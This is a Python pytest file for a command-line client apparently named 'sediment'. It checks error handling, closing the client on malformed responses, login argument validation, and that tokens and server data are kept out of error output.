    "detail", [{"reason": ["bad"]}, {"reason": "unknown"}, {"code": "unknown"}]
)
def test_unknown_structured_error_detail_remains_bounded(detail):
    import httpx

    assert (
        api_client._error_detail(httpx.Response(409, json={"detail": detail}))
        == "server error (409)"
    )


@pytest.mark.parametrize("payload", [b"not JSON", b"[" * 8192])
def test_malformed_session_response_closes_client(monkeypatch, payload):
    import httpx

    monkeypatch.setenv("SEDIMENT_URL", "https://testserver")
    monkeypatch.setenv("SEDIMENT_SESSION_TOKEN", "test-token")
    http = httpx.Client(
        transport=httpx.MockTransport(
            lambda request: httpx.Response(200, content=payload)
        )
    )
    monkeypatch.setattr(api_client, "_http", lambda: http)
    with pytest.raises(api_client.ClientError, match="invalid JSON"):
        api_client.get_json("/query/session/example", limit=8192)
    assert http.is_closed


def test_invalid_fact_counts_are_rejected_without_echoing_server_data(
    monkeypatch, capsys
):
    monkeypatch.delenv("SEDIMENT_DATABASE_URL", raising=False)
    monkeypatch.setattr(cli, "maybe_warn_version_skew", lambda: None)
    response = {
        "sessions": 1,
        "tables": {"inference_calls": {"total": "sensitive", "visible": 1}},
        "quarantine_revision": 0,
    }
    monkeypatch.setattr(cli, "get_json", lambda path: response)
    assert cli.main(["facts"]) == 1
    captured = capsys.readouterr()
    assert captured.out == ""
    assert "Check the server version" in captured.err
    assert "sensitive" not in captured.err


def test_login_rejects_extra_arguments_without_printing_them(capsys):
    with pytest.raises(SystemExit) as exc:
        cli.main(["login", "https://example.invalid", "misplaced-secret"])
    output = capsys.readouterr()
    assert exc.value.code == 2
    assert "misplaced-secret" not in output.err + output.out
    assert "--with-token" in output.err


def test_piped_login_does_not_read_or_prompt_without_with_token(
    tmp_path, monkeypatch, capsys
):
    stream = io.StringIO("misplaced-secret\n")
    monkeypatch.setattr(sys, "stdin", stream)
    monkeypatch.setattr(api_client, "CONFIG_PATH", tmp_path / "config.json")
    assert cli.main(["login", "--server", "https://example.invalid"]) == 1
    assert stream.tell() == 0
    assert "--with-token" in capsys.readouterr().err
    assert not api_client.CONFIG_PATH.exists()


def test_interactive_login_can_cancel_before_authentication(
    tmp_path, monkeypatch, capsys
):
    monkeypatch.setattr(api_client, "CONFIG_PATH", tmp_path / "config.json")
    monkeypatch.setattr(cli, "_interactive", lambda: True)

    def interrupt(*args, **kwargs):
        assert "Ctrl+C" in args[0]
        raise KeyboardInterrupt

    monkeypatch.setattr(cli.click, "prompt", interrupt)
    assert cli.main(["login"]) == 130
    assert "Interrupted" in capsys.readouterr().err
    assert not api_client.CONFIG_PATH.exists()


def test_no_stdin_descriptor_does_not_prompt_or_traceback(monkeypatch, capsys):
    monkeypatch.setattr(sys, "stdin", None)
    assert cli.main(["login", "--with-token", "https://example.invalid"]) == 1
    assert "no token on stdin" in capsys.readouterr().err


@pytest.mark.parametrize(
    "second",
    [["--server", "https://other.invalid"], ["--server=https://other.invalid"]],
)
def test_repeated_server_fails_before_reading_a_token(
    second, tmp_path, monkeypatch, capsys
):
    stream = io.StringIO("private-token\n")
    monkeypatch.setattr(sys, "stdin", stream)
    monkeypatch.delenv("SEDIMENT_SESSION_TOKEN", raising=False)
    monkeypatch.setattr(api_client, "CONFIG_PATH", tmp_path / "config.json")
    api_client.write_config({"current": "https://saved.invalid"})
    original = api_client.CONFIG_PATH.read_bytes()
    monkeypatch.setattr(cli, "probe_me", lambda *args: pytest.fail("attempted login"))

    with pytest.raises(SystemExit) as error:
        cli.main(
            ["login", "--with-token", "--server", "https://first.invalid", *second]
        )
    assert error.value.code == 2
    assert stream.tell() == 0
    assert api_client.CONFIG_PATH.read_bytes() == original
    message = capsys.readouterr().err
    assert "--server" in message and "once" in message
    assert ".invalid" not in message and "private-token" not in message


@pytest.mark.parametrize(
    "host,port", [("127.0.0.1", 8080), ("::1", 8080), ("127.0.0.1", 0)]
)
def test_custom_root_login_instruction_works_with_piped_token(
    host, port, app_transport, monkeypatch, capsys
):
    cli._startup_instructions(
        host, port, app_transport / "custom/server.env", generated=True, external=False
    )
    output = capsys.readouterr().out
    assert "operator token" in output
    command = next(
        line.strip()
        for line in output.splitlines()
        if line.strip().startswith("sediment login")
    )
    if port == 0:
        assert "assigned port" in output and "PORT" in command
        command = command.replace("PORT", "49152")
    args = shlex.split(command)
    assert "--with-token" in args
    monkeypatch.setattr(sys, "stdin", io.StringIO("test-operator-token-3a7e-2f6c\n"))
    assert cli.main(args[1:]) == 0
    address = "[::1]" if host == "::1" else host
    assert api_client.read_config()["current"] == f"http://{address}:{port or 49152}"
